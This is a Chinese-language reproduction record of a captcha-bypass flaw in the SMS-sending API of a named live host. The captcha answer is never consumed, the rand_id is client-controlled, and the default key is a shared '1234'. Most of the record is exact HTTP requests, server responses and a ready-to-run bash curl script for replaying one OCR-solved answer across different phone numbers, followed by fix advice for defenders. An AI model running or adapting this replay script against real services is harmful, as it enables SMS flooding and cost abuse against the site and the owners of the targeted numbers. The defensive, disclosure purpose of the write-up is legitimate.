# 短信接口图形验证码「答案不消费 + 客户端可控 rand_id」复现记录

## 0. 前置
- 目标：https://<HOST>（本例 api.st.xunying.co），无需账号/登录态
- 直连，必须 `curl --noproxy '*'`
- 能离线识别该 4 位纯色数字码（ddddocr 按色块切字；见 id 787 脚本）
- 已知目标暴露两个接口：
  - GET  /api/Exhibitionhall/otherCaptchaByRedis?phone=<PHONE>&rand_id=<RID>
  - POST /api/v1/sendsms   (form-urlencoded)

## 1. rand_id 由客户端指定并被原样回显（= Redis 键）
GET /api/Exhibitionhall/otherCaptchaByRedis?phone=13800138000&rand_id=replay01 HTTP/2
Host: <HOST>

HTTP 200
{"code":200,"msg":"ok","data":{"image":"data:image/png;base64,...","rand_id":"replay01"}}

## 2. 只需解一次码
本地识别上一步 image → 答案 8353

## 3. 首次提交：过码并进入业务分支
POST /api/v1/sendsms HTTP/2
Host: <HOST>
Content-Type: application/x-www-form-urlencoded

mobile=13800138000&type=login&sms_verification_code=8353&rand_id=replay01

HTTP 501
{"code":501,"msg":"请先注册。"}

## 4. 原样重放同一 body → 答案未被消费
POST /api/v1/sendsms  （与第 3 步完全相同的 body）
HTTP 501 {"code":501,"msg":"请先注册。"}
# 注意：不是「图形验证码已失效」，说明 Redis 中的答案校验后未删除

## 5. 换手机号复用同一答案 → 答案不与号码/会话绑定
POST /api/v1/sendsms
mobile=13900000007&type=login&sms_verification_code=8353&rand_id=replay01
HTTP 501 {"code":501,"msg":"请先注册。"}

## 6. 阴性对照（缺一不可）
# 6.1 同 rid 错答案
POST /api/v1/sendsms
mobile=13800138000&type=login&sms_verification_code=0000&rand_id=replay01
HTTP 200 {"code":0,"msg":"图形验证码错误"}

# 6.2 从未取过码的 rid
POST /api/v1/sendsms
mobile=13800138000&type=login&sms_verification_code=8353&rand_id=replay02
HTTP 200 {"code":0,"msg":"图形验证码已失效"}
# → 证明第 3 步的 501 确实由正确答案触发，且 rand_id 就是 Redis 键

## 7. 缺省 rand_id 固定为 1234（全局共享键）
GET /api/Exhibitionhall/otherCaptchaByRedis?phone=13800138000   （不传 rand_id）
HTTP 200 data.rand_id = "1234"

POST /api/v1/sendsms
mobile=13800138000&type=login&sms_verification_code=7421&rand_id=1234
HTTP 501 {"code":501,"msg":"请先注册。"}

## 8. 判据汇总
| 观察 | 结论 |
| --- | --- |
| 同 rid 同答案重复提交仍进入业务分支 | 答案不消费，可无限重放 |
| 换 mobile 后同 rid 同答案仍通过 | 答案不与手机号/会话绑定 |
| 同 rid 错答案 → 图形验证码错误 | 校验点确实存在、501 非假阳性 |
| 未取码 rid → 图形验证码已失效 | rand_id 即服务端存储键 |
| 不传 rand_id → 回显 1234 | 缺省键固定，全局共享 |

## 9. 一键复现（bash 骨架）
```bash
H='https://<HOST>'
RID='replay01'
ANS='8353'          # 由第 1 步图片离线识别得到

curl -sS --noproxy '*' "$H/api/Exhibitionhall/otherCaptchaByRedis?phone=13800138000&rand_id=$RID"
F="mobile=13800138000&type=login&sms_verification_code=$ANS&rand_id=$RID"

curl -sS --noproxy '*' -X POST "$H/api/v1/sendsms" -H 'Content-Type: application/x-www-form-urlencoded' --data "$F"   # 首次
curl -sS --noproxy '*' -X POST "$H/api/v1/sendsms" -H 'Content-Type: application/x-www-form-urlencoded' --data "$F"   # 重放，应同样过码
curl -sS --noproxy '*' -X POST "$H/api/v1/sendsms" -H 'Content-Type: application/x-www-form-urlencoded' \
     --data "mobile=13900000007&type=login&sms_verification_code=$ANS&rand_id=$RID"                                   # 换号复用
# 对照
curl -sS --noproxy '*' -X POST "$H/api/v1/sendsms" -H 'Content-Type: application/x-www-form-urlencoded' \
     --data "mobile=13800138000&type=login&sms_verification_code=0000&rand_id=$RID"                                    # 期望 图形验证码错误
curl -sS --noproxy '*' -X POST "$H/api/v1/sendsms" -H 'Content-Type: application/x-www-form-urlencoded' \
     --data "mobile=13800138000&type=login&sms_verification_code=$ANS&rand_id=replay02"                                # 期望 图形验证码已失效
```

## 10. 修复建议（给防守方）
- 答案校验后立即删除该 key（GETDEL / DEL 原子消费），并设置短 TTL
- rand_id 必须服务端生成，拒绝客户端传入值
- 答案与 phone（及会话/IP）绑定，校验通过即作废
- 默认 rand_id 必须为随机值，禁止 1234 这类可枚举/共享缺省
